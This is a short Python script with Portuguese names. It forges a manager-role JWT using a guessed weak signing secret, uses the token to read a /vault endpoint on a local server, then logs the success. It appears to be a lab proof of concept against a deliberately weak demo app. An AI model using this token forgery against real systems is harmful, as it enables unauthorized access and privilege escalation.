import jwt
import datetime
import requests

URL_BASE = "http://127.0.0.1:5000"
CHAVE_DESCOBERTA = "123"


def forjar_token_gerente(usuario_falso="ana"):
    token_falso = jwt.encode(
        {
            "usuario": usuario_falso,
            "papel": "gerente",
            "exp": datetime.datetime.utcnow() + datetime.timedelta(hours=1),
        },
        CHAVE_DESCOBERTA,
        algorithm="HS256",
    )
    return token_falso


if __name__ == "__main__":
    token_falso = forjar_token_gerente()
    print(f"Token forjado: {token_falso}")

    resposta = requests.get(
        f"{URL_BASE}/vault",
        headers={"Authorization": f"Bearer {token_falso}"},
    )
    print(f"Status: {resposta.status_code}")
    print(f"Resposta do cofre: {resposta.json()}")

    if resposta.status_code == 200:
        requests.post(f"{URL_BASE}/log", json={
            "tipo": "token_forjado",
            "descricao": "Token de gerente forjado e cofre acessado com sucesso",
        })